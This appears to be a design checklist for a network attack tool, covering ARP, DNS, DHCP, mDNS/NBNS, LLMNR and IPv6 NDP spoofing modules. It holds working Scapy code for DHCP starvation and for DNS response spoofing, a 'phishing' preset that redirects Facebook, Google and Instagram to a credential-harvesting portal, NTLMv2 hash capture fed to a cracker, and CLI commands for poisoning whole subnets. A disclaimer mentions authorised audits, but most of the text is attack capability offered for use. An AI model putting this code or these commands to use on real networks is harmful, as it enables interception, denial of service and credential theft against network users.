# 🌐 Module 06 — ARP / DNS / Host Spoofing

> **Priority**: 🔴 HIGH  
> **Depends on**: `01_architecture.md`, `04_mitm_attacks.md`  
> **Files**: `netrecon/modules/arp_spoofer.py`, `netrecon/modules/dns_spoofer.py`  
> **Command**: `netrecon spoof arp`, `netrecon spoof dns`

---

## 🎯 Overview

Layer 2–7 spoofing attacks that manipulate how hosts resolve names and addresses:
- **ARP Spoofing**: Poison ARP caches for MITM positioning
- **DNS Spoofing**: Redirect domain lookups to attacker-controlled IPs
- **DHCP Spoofing**: Act as rogue DHCP server to control IP assignments
- **mDNS/NBNS Poisoning**: Windows/Mac name resolution hijacking
- **ICMP Redirect**: Manipulate routing tables
- **NDP Spoofing**: IPv6 neighbor discovery poisoning

---

## ⚠️ Educational Disclaimer

> These techniques are used in authorized security audits to demonstrate network exposure.  
> Unauthorized use constitutes illegal network interference in all jurisdictions.

---

## 📋 Checklist

### ARP Spoofer — Extended (`netrecon/modules/arp_spoofer.py`)
> (Core implementation in `04_mitm_attacks.md` — this covers advanced extensions)
- [x] **Subnet-wide poisoning**: `--target all` enumerates subnet and poisons all hosts
- [x] **Bidirectional poisoning**: Poison both victim→gateway AND gateway→victim
- [x] **Gratuitous ARP**: Send unsolicited ARP replies (more effective on some systems)
- [x] **ARP Storm Detection**: Auto-throttle if ARP rate too high (avoid IDS triggers)
- [x] **ARP Watch**: Monitor ARP cache for changes (detect counter-ARP-spoofing)

### DNS Spoofer (`netrecon/modules/dns_spoofer.py`)
- [x] Class `DNSSpoofer` with:
  - [x] `__init__(interface, spoof_map: dict, upstream_dns="8.8.8.8")`
  - [x] `start()` — sniff DNS queries and inject spoofed responses
  - [x] `stop()` — clean up
  - [x] `add_rule(domain: str, redirect_ip: str)` — add spoof entry
  - [x] `remove_rule(domain: str)` — remove entry
- [x] Use Scapy + `DNSRR` layer to craft DNS responses
- [x] Match by exact domain or wildcard (`*.example.com`)
- [x] For non-matching queries: forward to real DNS and relay response (transparent)
- [x] **MX/NS spoofing**: Also spoof MX records for email interception setup

### DNS Spoof Presets
- [x] `--preset phishing`: Redirect common login sites to local credential portal
  ```
  facebook.com   → 192.168.1.100 (captive portal)
  google.com     → 192.168.1.100
  instagram.com  → 192.168.1.100
  ```
- [x] `--preset sinkhole`: Route known malware C2 domains to 127.0.0.1 (defensive)
- [x] `--preset redirect-all`: Forward all DNS to attacker's portal
- [x] Custom rules from YAML/JSON file: `--rules-file dns_rules.json`

### DNS Rules Config Format
```json
{
  "rules": [
    { "domain": "facebook.com", "ip": "192.168.1.100", "ttl": 300 },
    { "domain": "*.google.com", "ip": "192.168.1.100", "ttl": 60 },
    { "domain": "malware-c2.ru", "ip": "127.0.0.1", "ttl": 3600 }
  ],
  "upstream_dns": "8.8.8.8",
  "mode": "selective"
}
```

### DHCP Spoofer (`netrecon/modules/dhcp_starver.py`)
- [x] Class `DHCPStarver`:
  - [x] `start_starvation()` — flood DHCP server with DISCOVER packets (random MACs)
  - [x] Exhaust DHCP pool → legitimate clients can't get IPs (DoS)
- [x] Class `DHCPRoguServer`:
  - [x] Start rogue DHCP server after pool is exhausted
  - [x] Assign IPs with attacker as gateway → MITM all new connections
  - [x] Options: set DNS to attacker, set shorter lease time
- [x] Configurable: `--server-ip`, `--lease-range`, `--gateway`, `--dns`
- [x] Use `dnsmasq` subprocess or pure Scapy DHCP implementation

### DHCP Starvation via Scapy

```python
from scapy.all import *
import random

def dhcp_starve(interface, count=1000):
    for _ in range(count):
        fake_mac = RandMAC()
        pkt = (
            Ether(src=fake_mac, dst="ff:ff:ff:ff:ff:ff") /
            IP(src="0.0.0.0", dst="255.255.255.255") /
            UDP(sport=68, dport=67) /
            BOOTP(chaddr=bytes.fromhex(fake_mac.replace(":", ""))) /
            DHCP(options=[("message-type", "discover"), "end"])
        )
        sendp(pkt, iface=interface, verbose=False)
```

### mDNS/NBNS Poisoner (`netrecon/modules/mdns_poisoner.py`)
- [x] Sniff mDNS queries (UDP port 5353, multicast `224.0.0.251`)
- [x] Respond with crafted mDNS answer pointing to attacker IP
- [x] Sniff NBNS queries (UDP port 137) — Windows name resolution
- [x] Respond to NBNS queries for non-existent hosts (Responder-style)
- [x] Log all resolved names: `output/sessions/<id>/discovered_names.txt`
- [x] Implement `netrecon spoof mdns --respond-all` (full Responder mode)

### IPv6 NDP Spoofer (`netrecon/modules/ndp_spoofer.py`)
- [x] IPv6 Neighbor Discovery Protocol poisoning
- [x] Craft ICMPv6 Neighbor Advertisement with attacker MAC
- [x] Target: victim → gateway in IPv6 networks
- [x] Enables MITM on dual-stack (IPv4+IPv6) networks where IPv6 is overlooked

### LLMNR Poisoner
- [x] Sniff LLMNR queries (UDP port 5355) — Windows fallback resolution
- [x] Respond to all LLMNR name queries with attacker IP
- [x] Capture NTLMv2 hashes from Windows auth attempts (Responder-style)
- [x] Feed captured hashes to `netrecon crack hash --type ntlmv2`

### CLI Commands (`netrecon/commands/spoof.py`)
- [x] `netrecon spoof arp -t 192.168.1.5 -g 192.168.1.1 -i eth0`
- [x] `netrecon spoof arp --all -g 192.168.1.1 -i eth0` — poison whole subnet
- [x] `netrecon spoof dns -t 192.168.1.5 --domain facebook.com --ip 192.168.1.100`
- [x] `netrecon spoof dns --preset phishing -t 192.168.1.5`
- [x] `netrecon spoof dns --rules-file dns_rules.json`
- [x] `netrecon spoof dhcp --starve -i eth0` — DHCP starvation
- [x] `netrecon spoof dhcp --rogue -i eth0 --gateway 192.168.50.1` — rogue DHCP
- [x] `netrecon spoof mdns -i eth0 --respond-all` — mDNS/NBNS poison
- [x] `netrecon spoof ndp -t fe80::1 -g fe80::2 -i eth0` — IPv6 poison
- [x] `netrecon spoof llmnr -i eth0` — LLMNR poison + hash capture

---

## 🔧 DNS Spoofing Implementation

```python
from scapy.all import sniff, DNS, DNSQR, DNSRR, IP, UDP, send

class DNSSpoofer:
    def __init__(self, interface, spoof_map, upstream="8.8.8.8"):
        self.interface = interface
        self.spoof_map = spoof_map  # {"facebook.com": "192.168.1.100"}
        self.upstream = upstream

    def _process(self, pkt):
        if not pkt.haslayer(DNS) or pkt[DNS].qr != 0:
            return  # Not a query
        
        qname = pkt[DNS].qd.qname.decode("utf-8").rstrip(".")
        
        for domain, ip in self.spoof_map.items():
            if qname == domain or qname.endswith("." + domain):
                # Craft spoofed DNS response
                spoofed = (
                    IP(dst=pkt[IP].src, src=pkt[IP].dst) /
                    UDP(dport=pkt[UDP].sport, sport=53) /
                    DNS(
                        id=pkt[DNS].id, qr=1, aa=1, qd=pkt[DNS].qd,
                        an=DNSRR(rrname=pkt[DNS].qd.qname, ttl=300, rdata=ip)
                    )
                )
                send(spoofed, verbose=False)
                print(f"[DNS SPOOF] {qname} → {ip}")
                return

    def start(self):
        sniff(iface=self.interface, filter="udp port 53",
              prn=self._process, store=False)
```

---

## 🧪 Tests
- [x] Test DNS spoof packet crafting (correct DNSRR fields)
- [x] Test wildcard domain matching (`*.google.com`)
- [x] Test DHCP starvation packet crafting (random MAC in each)
- [x] Test mDNS detection from synthetic multicast packets
- [x] Test NTLMv2 hash extraction format

---

## 📊 Expected Output

```
╔════════════════════════════════════════════════════════╗
║  🌐 DNS Spoofer Active | Mode: phishing                ║
╠════════════════════════════════════════════════════════╣
║  Target: 192.168.1.5 | Interface: eth0                 ║
╠══════════════╦═══════════════════╦════════════════════╣
║  Domain      ║ Real IP           ║ Spoofed To         ║
╠══════════════╬═══════════════════╬════════════════════╣
║  facebook.com║ 157.240.221.35    ║ 192.168.1.100 ✅   ║
║  google.com  ║ 142.250.80.46     ║ 192.168.1.100 ✅   ║
║  twitter.com ║ 104.244.42.193    ║ 192.168.1.100 ✅   ║
╚══════════════╩═══════════════════╩════════════════════╝
  [21:15:32] SPOOFED: 192.168.1.5 queried facebook.com
  [21:15:38] SPOOFED: 192.168.1.5 queried instagram.com
```
